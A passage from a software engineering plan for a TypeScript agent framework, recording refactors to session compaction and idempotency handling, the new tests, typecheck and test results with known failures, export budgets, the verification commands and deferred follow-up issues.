      - kernel-run simplification list (keepNewest helpers, `isCompactionEntryData`, `ALL_TOOL_CAPABILITY_KINDS`, `throwIfAborted`/`isRunControlError`, `_lastAssistantText`, `_metadata`, `idempotencyKey` dedup)
  - Test Cases to Write:
    - `compaction_keeps_newest_checkpoint_limits_and_links` (existing cases stay green over the one helper).
    - `malformed_compaction_entry_rejected_by_store_snapshot` (the stricter check on the store path).
    - `idempotency_key_retry_behavior_matches_docs`: a same-tip append with the same key rejects as a duplicate on the memory store, as conformance requires.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no, unless the `idempotencyKey` decision changes the memory store's dedup (then yes, documented)
    - Docs pages to create/edit:
      - `docs/agent.md`: `idempotencyKey` (conditional)
      - `CHANGELOG.md`: `## [Unreleased]`, Changed (conditional)
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`
  - Notes (executed 2026-12-13):
    - **What changed.**
      - `session/compaction-runner.ts`: `keepNewestRunCheckpoint` and `keepNewestSessionLimits` are one `keepNewest(entries, data, throughIndex, match)`. A new `keepPinnedEntries` computes `throughIndex` once and applies checkpoint → links → limits, the order of the old nested calls. `keepLinksEntry` stays separate (it keeps the *oldest* match and prepends), now taking `throughIndex`.
      - `isCompactionEntryData`: the stricter body (with `strategy`/`trigger`) is defined and exported in `src/session-stores.ts`. Its looser copy is gone. `compaction.ts` re-exports it, so the root barrel and `store-codecs/src/branch-tail.ts` are unchanged. `session/fork.ts` and `session/compaction-runner.ts` still import it from `compaction.js`.
      - `ALL_TOOL_CAPABILITY_KINDS` is exported from `src/tools.ts` (internal, not on a barrel), and `session/assemble.ts` imports it. The `as const satisfies` copy is gone.
      - `throwIfAborted`: `helpers.ts` re-exports `loop/dispatch.ts`'s, so its own wrapper is gone. The session modules keep importing it from `../helpers.js`.
      - `isRunControlError` (`loop/dispatch.ts`) replaces `isSuspended || isLoopStateError || isDelegationSuspended` in `resolveToolCall` (`src/tools.ts`), which imports it from `./loop/dispatch.js` directly (`dispatch.ts` imports neither `tools.ts` nor `loop/index.ts`, so there is no cycle). `isLoopStateError` is deleted. `isSuspended` and `isDelegationSuspended` stay for their other uses. The doc comment on `isRunControlError` no longer says it "mirrors `src/tools.ts`".
      - Dead code deleted: `_lastAssistantText` (`assemble.ts`) and `applyPendingSteers`'s unused `metadata` parameter (`session/events.ts`, the `session.ts` delegate, `SessionHost` in `session/types.ts`, the `assemble.ts` caller).
      - `idempotencyKey`: no code change. Every store dedups on (session, key, `expectedParentId`), so appends at different parents never collide. `docs/agent.md` "One writer per session" now says what the key does.
    - **Tests.**
      - `src/__tests__/compaction-pinned-entries.test.ts` (new) covers `compaction_keeps_newest_checkpoint_limits_and_links`: one compaction pins the links entry (prepended), the compactor's ids, the newest checkpoint and the newest limits, in that order, and leaves the older checkpoint and limits unpinned. A second case checks that an entry after `throughEntryId`, or an id already kept, is not pinned again.
      - `src/__tests__/session-stores.test.ts` adds `malformed_compaction_entry_rejected_by_store_snapshot`: `strategy: 7` is not read as a compaction by `rebuildSessionContext` (entries and reader overloads) or `readSessionSnapshot`. The old store check accepted it and hid both messages. It also adds `idempotency_key_retry_behavior_matches_docs`: the same key at the same parent rejects with `idempotencyDuplicate`, and at the next parent it appends.
    - **Checks.**
      - `bun run typecheck` green. `biome lint` clean on the touched files.
      - `bun test --timeout=0 src`: 8,245 pass, 6 fail. Five are the ones Tasks 12 and 13 recorded (host-surface gate, network-free guard, three browser-tool tests that fail only in the combined run). The sixth, Discord `draft_preview_is_rate_bounded_and_deleted_after_final`, fails under load and passes 13/0 alone.
      - Host-builder 89/0. Store codecs/sqlite/jsonl and compaction 218/0. `docs.test.ts` 71/0.
      - `host-builder-index` regenerated: `errors.json` line moves, and `api.json` now carries the `isCompactionEntryData` doc summary.
    - **Budgets.** `kernel.rootExports` and `exportCounts["@arnilo/prism"]` 1,707 → 1,708 (+1, `ALL_TOOL_CAPABILITY_KINDS`; the gate counts unique names under `src/`), with dated reasons. `kernel.sourceLines` went down (the gate's overage fell from +544 to +501, all of it other uncommitted work). Non-null assertions in `src` 573 → 572. `bun scripts/release.mjs gate` still stops at the kernel tarball budget, on other uncommitted work only: packed/unpacked bytes, sourceLines +501, rootExports +66.
    - **No public export moved or retired.** `isCompactionEntryData` keeps its root export and signature, so there is no compat baseline diff and no sweep.
    - `CHANGELOG.md` `## [Unreleased]` Changed: the store path's stricter compaction check and the `idempotencyKey` docs.

## Verification (whole plan)

- `timeout 900 bun run build:core`
- `timeout 900 bun run typecheck`
- `timeout 900 bun test --timeout=0 src/__tests__/leak-sessions.test.ts src/__tests__/event-subscriber.test.ts src/__tests__/run-start-claim.test.ts src/__tests__/session-close-live-run.test.ts src/__tests__/session-async-dispose.test.ts src/__tests__/session-run-guards.test.ts src/__tests__/ask-preview.test.ts src/__tests__/run-cost-growth.test.ts src/__tests__/history-repair.test.ts src/__tests__/hook-bus.test.ts`
- `timeout 900 bun test --timeout=0 src/__tests__/resume-once.test.ts src/__tests__/session-resume.test.ts src/__tests__/resume-gate-integrity.test.ts src/__tests__/tool-parallel-rounds.test.ts src/__tests__/tool-effects.test.ts src/__tests__/prefix-stability-conformance.test.ts`
- `timeout 900 bun test --timeout=0 scripts/benchmark-session-turn.test.mjs scripts/limits-inventory.test.mjs`
- `timeout 900 bun run --filter @arnilo/prism-hosts test`
- `timeout 900 bun run --filter @arnilo/prism-extensions test`
- `timeout 900 bun run --filter @arnilo/prism-agent test`
- `timeout 600 bun scripts/host-builder-index.mjs --check`
- `timeout 900 bun test --timeout=0 src/__tests__/docs.test.ts`
- `timeout 3000 bun run test`
- `timeout 900 bun scripts/release.mjs gate`

## Compromises Made

- To be filled after tasks are completed and tests pass.

## Further Actions

- To be filled after task completion with improvements, rationale, and priority.
- Recorded by Task 1 (2026-12-12), for the handoff:
  - Workflow agent nodes (`packages/extensions/workflows/src/agent-node.ts:76-79`) never close their child handles; only `agent.dispose()` reaches them. P2, workflows owner.
  - Recorded by Task 4 (2026-12-12): a custom loop that ignores the abort and returns normally ends `completed`, even after a `session_closed` or `agent_disposed` abort (its tool calls are denied). Owner call: should `executeRun` end such a run `aborted` with the terminal code? P3.
  - Recorded by Task 4 (2026-12-12): `close()` / `dispose()` awaited from inside the run they end wait the full `backgroundSettleMs` (documented). Hosts with exit tools or commands should start them without awaiting. If a host needs it, an `AsyncLocalStorage`-based re-entry check could live in `node/`. P3.
  - Recorded by Task 13 (2026-12-12): a durable tool call whose effect already completed (`ToolEffectStore.begin` answers `existing`) returns the stored result with no `tool.completed` event and no terminal ledger row; it is the one dispatch outcome that skips `settleToolCall` (`src/tools.ts`, the `replayed` outcome). Owner call: settle a replay as `finished` (one event, one row marked as a replay), or document that a replay is silent. P3.
  - An agent-level `config.idempotencyKey` plus `checkout()` to a parent where an earlier run appended with that key rejects the deliberate branch as an idempotency duplicate, and `session.ts:1686` records no `tipConflict`. Owner call: scope the key per run, or document it as a run-level option only. P2.
